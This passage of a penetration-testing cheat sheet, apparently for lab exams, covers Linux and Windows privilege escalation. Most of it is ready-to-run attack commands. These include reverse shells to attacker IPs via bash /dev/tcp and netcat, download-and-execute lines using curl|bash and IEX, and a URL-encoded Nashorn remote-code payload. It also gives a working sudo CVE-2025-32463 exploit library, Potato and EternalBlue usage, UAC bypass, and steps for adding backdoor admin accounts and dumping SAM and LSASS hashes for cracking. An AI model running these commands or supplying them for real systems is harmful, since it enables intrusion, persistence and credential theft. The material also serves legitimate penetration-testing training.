> 💡 **Why does this work?** When less is opened with sudo, it has root access. `!/bin/sh` means: "Open a shell from less!" And because it is less root, Shell is also rooted.

---

### 6.20.11 Attack 8: Kernel Exploit

**Condition:** `uname -r` showed that the kernel is very old and not patched

| Where to run it? | Order                                                                           | Simple reason                              |
| -------------- | ------------------------------------------------------------------------------- | -------------------------------------- |
| **target host**  | `uname -r`                                                                      | See what the kernel version is                     |
| **target host**  | `cat /etc/issue`                                                                | See what distribution it is (Ubuntu/Debian/...) |
| **Kali**       | `searchsploit "linux kernel Ubuntu 16 Local Privilege Escalation" \| grep "4."` | Find the right exploit for your kernel version  |
| **Kali**       | `cp /usr/share/exploitdb/exploits/linux/local/45010.c .`                        | Copy the source code of the exploit             |
| **Kali**       | `scp 45010.c joe@10.10.10.10:`                                              | Send the source code to the target machine         |
| **target host**  | `gcc 45010.c -o exploit`                                                        | compile (convert to executable)    |
| **target host**  | `./exploit`                                                                     | run                                |
| **target host**  | `id`                                                                            | Check if you are rooted or not                    |
|                | `ldd --version`                                                                 |                                        |

---

### 6.20.12 Attack 9: Automated Enumeration

**Condition:** None of the above is specified

| Where to run it? | Order | Simple reason |
|----------------|-------|-----------|
| **Kali** | `cp /usr/share/peass/linpeas/linpeas.sh .` | Copy the linPEAS tool |
| **Kali** | `python3 -m http.server 80` | Start a local server |
| **target host** | `curl http://10.10.10.10/linpeas.sh \| bash` | Download and run linPEAS automatically |
| **target host** | `./unix-privesc-check standard > output.txt` | Or use this simpler tool and pour the output into the file |

---

### 6.20.13 Quick Decision Summary (Tree)

```
1. Do this first:
    id → uname -r → sudo -l → env → find SUID → getcap → ls -l /etc/passwd → crontab

2. If the password was in env or bash_history?
    └──→ User Trails → su - root

3. If the cron job had a script that you could write?
    └── → Cron Jobs → Put reverse shell in it

4. If /etc/passwd was writable?
    └── → Writable Passwd → Add a user UID=0

5. If you found a SUID?
    └── → SUID Binaries → Take advantage with GTFOBins

6. If getcap shows cap_setuid?
    └── → Capabilities → Setuid(0) and get shell

7. If sudo -l allowed something?
    └── → Sudo Abuse → Escape from less or apt-get to shell

8. If the kernel was old?
    └── → Kernel Exploit → Compile and run

9. Was there none?
    └── → linPEAS or unix-privesc-check
```

I hope this is completely understandable! If you don't understand something, tell me so that I can open it more


```bash
python3 -c "import urllib.parse; print(urllib.parse.quote('PAYLOAD'))"
```
```bash
echo 'PAYLOAD' | jq -sRr @uri
```
```bash
curl http://10.10.10.10:8090/%24%7Bnew%20javax.script.ScriptEngineManager%28%29.getEngineByName%28%22nashorn%22%29.eval%28%22new%20java.lang.ProcessBuilder%28%29.command%28%27bash%27%2C%27-c%27%2C%27bash%20-i%20%3E%26%20/dev/tcp/10.10.10.10/4444%200%3E%261%27%29.start%28%29%22%29%7D/
```
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
---
```powershell
21,22,80,135,443,445,3389,5985,5986 | ForEach-Object { $test = Test-NetConnection 10.10.112.142 -Port $_ -WarningAction SilentlyContinue; if ($test.TcpTestSucceeded) { "[+] Port $_ is OPEN!" } }
```
```powershell
1..65535 | ForEach-Object { $client = New-Object System.Net.Sockets.TcpClient; $connection = $client.BeginConnect("10.10.112.142", $_, $null, $null); $wait = $connection.AsyncWaitHandle.WaitOne(100, $false); if ($wait -and $client.Connected) { "[+] Port $_ is OPEN!" }; $client.Close() }
```


### 6.20.14 First step: diagnosis (find out which tunnel to enter)

## 6.21 Systematic workflow of version checking and CVE

```bash
# 1. Collect copies (once, in one file)
{
  uname -a
  cat /etc/os-release
  sudo -V | head -1
  systemctl --version | head -1
  python3 --version; perl -v | head -2
  dpkg -l 2>/dev/null | awk '/^ii/{print $2, $3}'
} > /tmp/versions.txt 2>/dev/null

# 2. Mapping kernel to exploit
searchsploit --id "linux kernel $(uname -r | cut -d- -f1)"
linux-exploit-suggester.sh
./les.sh --cve 2>/dev/null | head -30

# 3. Service/product mapping
cvemap -product "$PRODUCT" -version "$VERSION" -severity high,critical
nuclei -u $URL -t http/cves/ -tags "$PRODUCT"
```

| Stage | Tools | Output |
|---|---|---|
| Kernel version | `uname -r` | Exact number to map |
| Package version | `dpkg -l` / `rpm -qa` | Exact version of libraries |
| General exploit | `searchsploit`, `les.sh` | Proof code path |
| Product CVE | `cvemap`, `nuclei` | ID and severity |
| Validation | `nuclei -tags` or manual PoC | Crash-free verification |

**Rule:** Do not run a kernel exploit blindly — the wrong version means a crash or panic. Verify first with `nuclei` or a non-destructive PoC, then execute.

## 6.22 CVE-2025-32463 — sudo -R (chroot) + NSS → root

**Mechanism:** `sudo -R <chroot>` reads the `nsswitch.conf` file from within the chroot directory and loads the NSS library **before** reducing access. By building a fake `nsswitch.conf` that points to the malicious `.so`, the constructor of that library is executed with `UID=0`.

```bash
# 1. Version check (1.9.14 to 1.9.17 are vulnerable)
sudo -V | head -1

# 2. PoC ready
git clone https://github.com/pr0v3rbs/CVE-2025-32463_chwoot.git
cd CVE-2025-32463_chwoot && chmod +x sudo-chwoot.sh && ./sudo-chwoot.sh
# ↳ If successful: root shell
```

```bash
# 3. Manual build — Destructive library
cat > /tmp/woot.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void woot(void) {
    setreuid(0,0); setregid(0,0);
    execl("/bin/bash","bash","-p",NULL);
}
EOF
mkdir -p /tmp/stage/woot/lib /tmp/stage/woot/etc
gcc -shared -fPIC -o /tmp/stage/woot/lib/libnss_woot.so.2 /tmp/woot.c

# 4. Fake nsswitch that points to the library
echo "passwd: /woot" > /tmp/stage/woot/etc/nsswitch.conf
cp /etc/group /tmp/stage/woot/etc/

# 5. Run from within the chroot directory
cd /tmp/stage && sudo -R woot woot
```

| Let's see | Meaning |
|---|---|
| `sudo -V` between `1.9.14` and `1.9.17` | Vulnerable (includes 1.9.16p2) |
| `root` output after execution | The success of Privesc |
| `sudo: you are not permitted` | The user is not in sudoers |

**NOTE:** This vulnerability does not require the user to be in `sudoers`, which makes it dangerous; It should only be able to run `sudo` with the `-R` parameter. If `sudo -l` gives "not allowed" error, still test this CVE.

## 6.23 Quick checklist of sudo versions

| Version | CVE | Take it |
|---|---|---|
| < 1.8.28 | CVE-2019-14287 | `sudo -u#-1 /bin/bash` |
| 1.8.2 – 1.8.31p2 / 1.9.0 – 1.9.5p1 | CVE-2021-3156 (Baron Samedit) | heap overflow with `sudoedit -s` |
| 1.9.14 – 1.9.17 | CVE-2025-32463 | `sudo -R` + NSS |
| 1.9.10 – 1.9.17 | CVE-2025-32462 | `--host` in sudoers |


# 7. Windows Privilege Escalation

## 7.1 🌳 The main Windows PrivEsc decision tree

```
You are not SYSTEM
 │
 ├─[1] whoami /priv → special privilege? (7.1)
 │        ├── SeImpersonate / SeAssignPrimaryToken → Potato (7.2)
 │        ├── SeDebugPrivilege   → Mimikatz / LSASS dump
 │        ├── SeBackupPrivilege → Read SAM/SYSTEM
 │        └── SeTakeOwnership → Take over the file
 │
 ├─[2] whoami /groups → Level of integration and membership? (7.3)
 │        ├── Administrators + Medium → UAC Bypass
 │        └── High → Direct to SYSTEM via service/task
 │
 ├─[3] systeminfo → Unpatched? (7.4)
 │ ├── SMBv1 + old → MS17-010 EternalBlue
 │        └── windows-exploit-suggester / Watson → CVE
 │
 ├─[4] Services (7.5–7.7)
 │ ├── Unquoted Service Path + writable directory → Copy the exe
 │        ├── Service ACL (DC=ChangeConfig) → sc config binPath
 │        └── PowerUp → Modifiable Service/Binary → Install-ServiceBinary
 │
 ├─[5] AutoElevate binary + Medium → UAC Bypass (fodhelper...) (7.8)
 │
 ├─[6] Scheduled Task with writable file/path → Rewrite (7.9)
 │
 ├─[7] Vulnerable third-party software (Druva/IObit) → CVE (7.10)
 │
 └─[8] Credentials (7.11)
          ├── reg query / findstr → password
          ├── ConsoleHost_history.txt / PuTTY sessions
          ├── SAM/SYSTEM dump → secretsdump
          ├── LSASS dump (comsvcs) → pypykatz
          └── unattend.xml / Autologon / GPP
```

## 7.2 Step 0: Basic information

```cmd
whoami
whoami /priv
whoami /groups
whoami /all
systeminfo
hostname
net user
net localgroup administrators
```

| Output | Diagnosis |
|-------|--------|
| `WS01\user` | Normal user |
| `Mandatory Label\Medium` | UAC enabled → Bypass required |
| `SeImpersonatePrivilege: Enabled` | → Potato family |
| `SeDebugPrivilege: Enabled` | → Mimikatz / token steal |
| `SeBackupPrivilege: Enabled` | → Read SAM/SYSTEM |
| `SeTakeOwnershipPrivilege` | → Take ownership of files |

**Golden tip:** If `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` is active → **Always** Potato (JuicyPotato, SweetPotato, BadPotato, RoguePotato, PrintSpoofer, SigmaPotato).

## 7.3 Privileges (whoami /priv)

```cmd
whoami /priv
whoami /all
whoami /priv | findstr /i "Impersonate"
```

**Output:**
```
Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
```

| Privilege | → Attack |
|-----------|--------|
| `SeImpersonatePrivilege: Enabled` | **Potato family** (7.2) |
| `SeAssignPrimaryTokenPrivilege` | Potato |
| `SeDebugPrivilege` | Mimikatz / dump LSASS |
| `SeBackupPrivilege` | reg save SAM/SYSTEM |
| `SeRestorePrivilege` | Write any file/registry |
| `SeTakeOwnershipPrivilege` | Possession of sensitive files |

**Services that give this privilege:**

| Service | Type |
|-------|-----|
| IIS | Application Pool Identity |
| MSSQL | Service Account |
| Jenkins | Service Account |
| Apache Tomcat | Service Account |

> **Golden rule:** If `SeImpersonate` or `SeAssignPrimaryToken` is enabled → **ALWAYS** Potato responds (IIS/MSSQL/Jenkins/Tomcat service accounts have this).

## 7.4 Potato Family (SeImpersonate → SYSTEM)

**Potato selection tree based on Windows version:**
```
Active SeImpersonate
 ├── Win 7–10 (up to 1809) / 2008–2016 → JuicyPotato
 ├── Win 10 / 2019 (no CLSID) → PrintSpoofer or RoguePotato
 ├── Newer / Public versions → SigmaPotato (GodPotato) → Most reliable today
 └── You have Meterpreter → getsystem
```

| Version | Tools | Order |
|------|--------|-------|
| JuicyPotato | Old (Win 7-10 1809) | `JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c c:\temp\nc.exe ..." -t *` |
| SweetPotato | Win 10/2016/2019 | `SweetPotato.exe -p nc.exe -a "10.10.14.107 8888 -e cmd.exe"` |
| BadPotato | PowerShell | `Invoke-BadPotato -Command "c:\temp\runme.bat"` |
| PrintSpoofer | Win 10/2019 | `PrintSpoofer.exe -i -c cmd` |
| RoguePotato | Win 2019+ | `RoguePotato.exe -r 10.10.14.107 -e "nc.exe ..."` |
| SigmaPotato | Win 10/11 | `.\SigmaPotato.exe 'nc64.exe LHOST LPORT -e cmd.exe'` |

### 7.4.1 Exploitation

**Method 1: PrintSpoofer (the simplest on 2019/10)**

```powershell
.\PrintSpoofer64.exe -i -c cmd
.\PrintSpoofer64.exe -c "nc64.exe LHOST 4444 -e cmd.exe"
.\PrintSpoofer64.exe -c "nc64.exe LHOST 4444 -e powershell"
```

After taking shell:

```cmd
net localgroup Administrators Eric.Wallows /add
net localgroup administrators
```

**Method 2: SigmaPotato / GodPotato (public and secure)**

```powershell
cd $env:TEMP
iwr -uri http://LHOST/SigmaPotato.exe -OutFile sp.exe
.\sp.exe "net user sysadmin CyberPunk2077! /add"
.\sp.exe "net localgroup administrators sysadmin /add"
.\sp.exe "reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f"
evil-winrm -i TARGET -u sysadmin -p 'CyberPunk2077!'
```

**Method 3: JuicyPotato (old, requires CLSID)**

```cmd
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c c:\temp\nc.exe LHOST 9999 -e cmd.exe" -t * -c {CLSID}
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c c:\temp\nc.exe 10.10.14.107 9999 -e cmd.exe" -t * -c {F7FD3FD6-9994-452D-8DA7-9A8FD87AEEF4}
.\jp.exe -t * -p nc.exe -a "-e cmd LHOST 4444"
.\jp.exe -t * -p nc.exe -a "-e cmd LHOST LPORT"
```

**Method 4: RoguePotato (2019+)**

```cmd
RoguePotato.exe -r LHOST -e "nc.exe LHOST 4444 -e cmd.exe" -l 9999
```

**Method 5: BadPotato (PowerShell)**

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.107:9999/Invoke-BadPotato.ps1')
(New-Object System.Net.WebClient).DownloadFile('http://10.10.14.107:9999/runme.bat','c:\temp\runme.bat')
Invoke-BadPotato -Command "c:\temp\runme.bat"
```

**Method 6: SweetPotato**

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.107:9999/SweetPotato.ps1')
SweetPotato -Command "c:\temp\runme.bat"
SweetPotato.exe -p nc.exe -a "LHOST 8888 -e cmd.exe"
```

**Method 7: msfconsole getsystem**

```bash
meterpreter > getsystem
# ...got system via technique 5 (Named Pipe Impersonation)
```

**listener:**

```bash
rlwrap -cAr nc -lvnp 443
rlwrap -cAr nc -lvnp LPORT
```

### 7.4.2 Why does it work?

`SeImpersonatePrivilege` allows a process to impersonate **another user's token**. Potato family creates a connection from SYSTEM with a trick and steals the token.

## 7.5 whoami /groups (UAC)

```cmd
whoami /groups | findstr /i "Mandatory"
net localgroup administrators
```

```
Administrators + Medium Integrity → UAC Bypass required (7.8)
High Integrity → Direct to SYSTEM:
  sc create sysx binPath= "cmd /c C:\temp\nc.exe LHOST 7778 -e cmd.exe" start= demand
  sc start sysx
```

## 7.6 Patch level / Kernel (MS17-010 etc.)

### 7.6.1 Enumeration

```bash
# Diagnosis of Kali
nmap -p445 --script smb-vuln-ms17-010 TARGET
nmap -p 445 --script smb-vuln-ms17-010 10.10.10.20
crackmapexec smb TARGET -M ms17-010
crackmapexec smb 10.10.10.20 -M ms17-010
```

**Output:**
```
Host script results:
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
```

```bash
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 10.10.10.20
run
# [+] 10.10.10.20:445 - Host is likely VULNERABLE to MS17-010!
```

```cmd
:: on target
systeminfo
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

### 7.6.2 diagnosis

| Sign | Meaning |
|-------|------|
| SMBv1 enabled (`SMBv1:True`) | EternalBlue prerequisite |
| Windows Server 2008/2012/2016 | Vulnerable versions |
| `Host is likely VULNERABLE` | Exploitable |
| Patch MS17-010 not installed | vulnerable |

**Note:** MS17-010 works on SMBv1. If SMBv1 is disabled, it will not work.

### 7.6.3 Exploitation (continued)

```bash
# EternalBlue (MS17-010) — Stable method with command
use auxiliary/admin/smb/ms17_010_command
set RHOSTS TARGET; set COMMAND "net user hacker P@ssw0rd /add && net localgroup administrators hacker /add"; run
use auxiliary/admin/smb/ms17_010_command
set RHOSTS 10.10.10.20
set COMMAND "net user hacker P@ssw0rd /add"
run

# or shell (MSF — more stable)
use exploit/windows/smb/ms17_010_psexec
set RHOSTS TARGET; set LHOST LHOST; run
use exploit/windows/smb/ms17_010_psexec
set RHOSTS 10.10.10.20
set LHOST 10.10.14.107
set payload windows/meterpreter/reverse_tcp
run

# windows-exploit-suggester
python windows-exploit-suggester.py --database *.xls --systeminfo sysinfo.txt
```

**Result:**
```
[+] 10.10.10.20:445 - Overwrite complete... SYSTEM session obtained!
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

> **WARNING:** Raw EternalBlue can BSOD; `ms17_010_psexec`/`_command` are more stable.

### 7.6.4 Why does it work? (continued)

EternalBlue is a **buffer overflow** in the SMBv1 protocol. By sending a special packet, it is possible to execute the desired code with SYSTEM access.

## 7.7 Unquoted Service Path

### 7.7.1 Enumeration (continued)

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows"
sc qc <ServiceName>
sc qc IObitUnSvr
sc sdshow IObitUnSvr
```

**Expected output:**

```
BINARY_PATH_NAME : C:\Program Files (x86)\IObit\IObit Uninstaller\IUService.exe
IObitUnSvr    IObit Uninstaller Service    C:\Program Files (x86)\IObit\IObit Uninstaller\IUService.exe
```

**sdshow:**
```
D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)
  (A;;CCDCLCSWRPWPLORC;;;S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-1001)
```

**SID `-1001` = dharding** → has `DC` (SERVICE_CHANGE_CONFIG).

### 7.7.2 Diagnosis (continued)

| Sign | Meaning |
|-------|------|
| Service path without `"` | Unquoted Service Path |
| Empty space in the path (`Program Files`) | Exploitable |
| User in `sc sdshow` with `DC` | You can change the config |
| Writable directory | It can create malicious files |

**Windows search paths for Unquoted Path:**

```
C:\Program.exe
C:\Program Files (x86)\IObit.exe
C:\Program Files (x86)\IObit\IObit Uninstaller.exe
C:\Program Files (x86)\IObit\IObit Uninstaller\IUService.exe
```

### 7.7.3 the tree

```
Service path without "" and spaces (C:\Program Files\...)
 ├── intermediate directory writable? → Check icacls
 │ Yes → copy malware.exe "C:\Program.exe" or "C:\Program Files\IObit.exe"
 │ → sc stop/start service → Run with SYSTEM
 └── No → Go to Service ACL (7.6)
```

### 7.7.4 Exploitation (continued)

```cmd
icacls "C:\Program Files (x86)\IObit\"
copy payload.exe "C:\Program Files (x86)\IObit.exe"
sc stop IObitUnSvr & sc start IObitUnSvr

# Build runme.bat
echo @echo off > C:\temp\runme.bat
echo start /b powershell.exe -exec bypass -enc <BASE64> >> C:\temp\runme.bat

# Change binPath
sc.exe stop IObitUnSvr
sc.exe config IObitUnSvr binPath="cmd.exe /c c:\temp\runme.bat"
sc.exe qc IObitUnSvr
sc.exe start IObitUnSvr
```

**Result:**
```
C:\Windows\system32> whoami
nt authority\system
```

### 7.7.5 Why does it work? (continued)

When the path is without `"`, Windows will search for intermediate paths. If you put a malicious file in `C:\Program.exe` or `C:\Program Files (x86)\IObit.exe`, Windows will run it with SYSTEM instead of the main service.

## 7.8 Service ACL Abuse (ChangeConfig)

```cmd
sc.exe sdshow <ServiceName>
accesschk.exe /accepteula -uwcqv "Everyone" *
accesschk.exe /accepteula -uwcqv <username> *
```

**Expected output:**

```
D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)
  (A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)
  (A;;CCDCLCSWRPWPLORC;;;S-1-5-21-...-1001)  ← dharding
```

| Code | Meaning |
|----|------|
| `DC` | SERVICE_CHANGE_CONFIG |
| `RP` | SERVICE_START |
| `WP` | SERVICE_STOP |

> In `sdshow` look for `DC` (SERVICE_CHANGE_CONFIG) for your SID. If you had `DC`:

```cmd
sc.exe config <ServiceName> binPath="cmd.exe /c c:\temp\runme.bat"
sc.exe stop <ServiceName> & sc.exe start <ServiceName>
```

## 7.9 PowerUp — Modifiable Service Binary

```powershell
powershell -ep bypass -command "& { . .\PowerUp.ps1; Invoke-AllChecks }"
```

**sign:**
```
ServiceName : GPGOrchestrator
Path        : "C:\Program Files\MilleGPG5\GPGService.exe"
ModifiableFile : C:\Program Files\MilleGPG5\GPGService.exe
AbuseFunction : Install-ServiceBinary -Name 'GPGOrchestrator'
```

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=LHOST LPORT=9999 -f exe -o payload.exe
```

```cmd
sc.exe stop GPGOrchestrator
copy payload.exe "C:\Program Files\MilleGPG5\GPGService.exe"
cp payload.exe "C:\Program Files\MilleGPG5\GPGService.exe"
sc.exe start GPGOrchestrator
```

```bash
rlwrap nc -lvnp 9999
```

## 7.10 UAC Bypass (AutoElevate)

### 7.10.1 Enumeration (continued)

```cmd
dir C:\Windows\System32\*.exe | findstr /i "fodhelper sdclt computerdefaults eventvwr cmstp"
sigcheck.exe -m C:\Windows\System32\ComputerDefaults.exe | findstr autoElevate
whoami /groups
# Mandatory Label\Medium Mandatory Level
net localgroup administrators
# user
# Administrator
dir C:\Windows\System32\ComputerDefaults.exe
reg query "HKCU\Software\Classes\ms-settings\Shell\Open\command" 2>nul
```

### 7.10.2 Diagnosis (continued)

| Sign | Meaning |
|-------|------|
| User in group `Administrators` | It can bypass UAC |
| `Medium Mandatory Level` | UAC is enabled |
| `ComputerDefaults.exe` available | AutoElevate binary |
| Write access to `HKCU` | You can change the registry |

| Binary | Hijack method |
|--------|-----------|
| `fodhelper.exe` | ms-settings |
| `ComputerDefaults.exe` | ms-settings |
| `sdclt.exe` | ms-settings / folder |
| `eventvwr.exe` | mscfile |
| `cmstp.exe` | INF |
| `wsreset.exe` | Not in some versions |
| `compmgmtlauncher.exe` | Not in some versions |

### 7.10.3 Exploitation (continued)

```cmd
:: ComputerDefaults / fodhelper (ms-settings hijack)
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "C:\temp\nc.exe LHOST 8888 -e cmd.exe" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "C:\temp\nc.exe 10.10.14.107 8888 -e cmd.exe" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /t REG_SZ /d "" /f

C:\Windows\System32\ComputerDefaults.exe
:: (or fodhelper.exe) → Shell with High Integrity
```

```bash
# On the Kali listener
nc -lvnp 8888
```

**Result:**
```
Connection received on 10.10.10.5
Microsoft Windows [Version 10.0.18362]
C:\Windows\system32> whoami
WS01\user (but with High Integrity)
```

**Note:** You are still user, but with **High Integrity** — that is, UAC is bypassed.

### 7.10.4 Upgrade to SYSTEM (after High Integrity)

```cmd
whoami /groups | find "Mandatory"
# Mandatory Label\High Mandatory Level
```

```cmd
sc create sysx binPath= "cmd.exe /c C:\temp\nc.exe 10.10.14.107 7778 -e cmd.exe" start= demand
sc start sysx
```

```bash
# On Kali
nc -lvnp 7778
```

**Result:**
```
C:\Windows\system32> whoami
nt authority\system
```

> After High Integrity, go to SYSTEM with a service (7.3).

### 7.10.5 Why does it work? (continued)

`ComputerDefaults.exe` is an **AutoElevate** binary. That is, when the Administrators user runs it, Windows runs it **without UAC prompt** and with **High Integrity**. Now, because we changed the `ms-settings` registry in HKCU, instead of Settings, our command is executed.

## 7.11 Scheduled Tasks

```cmd
schtasks /query /fo LIST /v | findstr /i "TaskName Run As Task To Run"
schtasks /query /fo LIST /v
schtasks /query /fo LIST /v | findstr /i "TaskName\|Run As\|Task To Run"
```

What are you looking for?
- A task that is executed with `SYSTEM`
- Writable file
- Writable path

> If the task that is executed with SYSTEM has a writable file/script → replace its content with payload and wait for execution.

## 7.12 Vulnerable third-party software

```cmd
wmic product get name,version
dir "C:\Program Files" /b & dir "C:\Program Files (x86)" /b
```

| Software            | Vulnerability              |
| -------------------- | ----------------------- |
| Druva InSync < 6.6.3 | RCE/privesc (port 6064) |
| IObit Uninstaller    | Unquoted Path           |
| Jenkins              | RCE via Script Console  |

### 7.12.1 Druva InSync (vulnerable version) — details

```cmd
wmic service get name,displayname,pathname | findstr /i /v "C:\Windows"
# inSyncCPHService    Druva inSync Client Service    C:\Program Files (x86)\Druva\inSync\...
type "C:\Program Files (x86)\Druva\inSync\licence.txt"
# Druva InSync 6.6.3
```

| Sign | Meaning |
|-------|------|
| Druva InSync service | Vulnerable version 6.6.3 |
| Open port 6064 | Vulnerable RPC endpoint |
| The service is running | Exploitable |

```bash
# Druva (MSF local)
use exploit/windows/local/druva_insync_insynccphwnet64_rcp_type_5_priv_esc
set session <ID>; set LHOST LHOST; run
set session 39
set LHOST 10.10.14.107
set LPORT 5555
run
```

**Result:**
```
[+] Sending packet (260 bytes) to 127.0.0.1:6064 ...
[*] Meterpreter session 41 opened
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

**WHY:** Druva InSync 6.6.3 has an **RPC** vulnerability that allows an attacker to execute code with SYSTEM access.

## 7.13 Credential Harvesting (Windows)

### 7.11.1 Registry and files

```cmd
:: Registry and files
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"   :: Autologon
findstr /si "password" C:\Users\*\*.txt C:\Users\*\*.xml C:\Users\*\*.ini C:\Users\*\*.config 2>nul
:: Example: type C:\Users\Administrator\Documents\Jenkins.bat
type C:\Users\Administrator\Documents\Jenkins.bat
:: net user Admin_129834765 $PASS /add
```

### 7.11.2 PowerShell History (Gold)

```powershell
(Get-PSReadlineOption).HistorySavePath
# C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
type C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
type *
```

**What to look for:** `admintool.exe` passwords, admin commands, internal tools path.

### 7.11.3 PuTTY sessions (plaintext password)

```powershell
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s
```

**Sample output:**
```
RegKey Value: "&('C:\Program Files\PuTTY\plink.exe') -pw 'Th3R@tC@tch3r' zachary@10.51.21.12 'df -h'"
# plink.exe -pw 'Th3R@tC@tch3r' zachary@10.51.21.12
```

```bash
xfreerdp3 /u:'zachary' /p:'Th3R@tC@tch3r' /v:TARGET
```

### 7.11.4 SAM/SYSTEM/SECURITY dump

```cmd
reg save HKLM\SAM C:\Windows\Tasks\sam.bak
reg save HKLM\SYSTEM C:\Windows\Tasks\system.bak
reg save HKLM\SECURITY C:\Windows\Tasks\security.bak
reg save HKLM\SAM C:\temp\sam.hiv
reg save HKLM\SECURITY C:\temp\sec.hiv
reg save HKLM\SYSTEM C:\temp\sys.hiv
```

```bash
wget http://10.10.10.13/temp/sam.hiv
wget http://10.10.10.13/temp/sec.hiv
wget http://10.10.10.13/temp/sys.hiv
impacket-secretsdump -sam sam.bak -system system.bak -security security.bak LOCAL
impacket-secretsdump -sam sam.hiv -security sec.hiv -system sys.hiv LOCAL
```

**Result:**
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:d0629f5539666892bf9ba4b34daa434c:::
user:1001:aad3b435b51404eeaad3b435b51404ee:a89f899fb9bcb2631435f54b7d9282f5:::
[*] LSA Secrets:
DefaultPassword: SomeoneSaveMe98
```

**Why:** `reg save` takes a copy of the hives. `secretsdump` parses these files and extracts NTLM hashes. These hashes can be used for **Pass-the-Hash**.

### 7.11.5 LSASS dump with comsvcs.dll

```powershell
Get-Process lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Windows\Tasks\lsass.dmp full
Get-ChildItem C:\Windows\Tasks\lsass.dmp
```

```bash
pypykatz lsa minidump lsass.dmp
# NTLM crack
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt --quiet
```

### 7.11.6 windows.old (if present) via evil-winrm

```powershell
download C:\windows.old\Windows\System32\SAM
download C:\windows.old\Windows\System32\SYSTEM
```

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

### 7.11.7 LocalAccountTokenFilterPolicy

> After admin: set `LocalAccountTokenFilterPolicy=1` to work remotely pass-the-hash.

```powershell
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```

### 7.11.8 admintool.exe Hash Compare

```cmd
admintool.exe whoami
# Enter administrator password:
# thread 'main' panicked ... left: "d41d8..." right: "05f8ba9f047f799adbea95a16de2ef5d"
```

```bash
hashcat -m 0 hash.txt rockyou.txt
# 05f8ba9f047f799adbea95a16de2ef5d:December31
```

---


## 7.14 Enumerating Windows


### 7.14.1 SID (Security Identifier)

S-R-X-Y
S-1-5-21-XXXXX-XXXXX-XXXXX-1001

| S      | S      | SID                                              |
| ------ | ------ | ------------------------------------------------ |
| R      | 1      | version                                          |
| X      | 5      | NT Authority                                     |
| Domain | 21-... | System ID                                      |
| RID    | 1001   | user<br>1000+ → normal users<br><1000 → Built-in |

| S-1-0-0                    | Nobody              |
| -------------------------- | ------------------- |
| S-1-1-0                    | Everybody           |
| S-1-5-11                   | Authenticated Users |
| S-1-5-18                   | Local System        |
| S-1-5-domainidentifier-500 | Administrator       |

| 🔤 Mask | 💡 Simple meaning   | What can you do?        | 🎯 for hacking               |
| ------- | -------------- | ------------------------- | ------------------------ |
| **F**   | Full Access    | Remove ✔ change ✔ replace ✔   | 🔴 Excellent (direct exploit) |
| **M**   | Modify         | Delete ✔ Change ✔ Create File ✔ | 🔴 very good              |
| **RX**  | Read + Execute | Run and read only       | ❌ lock (requires exploit)  |
| **R**   | Read Only      | Read only                | ❌ Useless               |
| **W**   | Write          | write only (limited)         | It depends            |
| **I**   | Inherited      | It came from the folder above       | ⚪ Just an explanation            |

| Mask | Meaning                                        |
| ---- | ------------------------------------------- |
| F    | Full Access — the file can be replaced |
| M    | Modify                                      |
| RX   | Read + Execute — cannot be replaced ❌     |
| R    | Read Only                                   |
| W    | Write Only                                  |
| I    | inherited                                   |

#### 7.14.1.1 Access Token
- User SID
- Groups SID
- Privileges
- context
#### 7.14.1.2 Primary Token
process token
#### 7.14.1.3 Impersonation Token
thread token
#### 7.14.1.4 Mandatory Integrity Control (MIC)
cant access even with permission
#### 7.14.1.5 Integrity Level

| Level     | Explanation            |
| --------- | ---------------- |
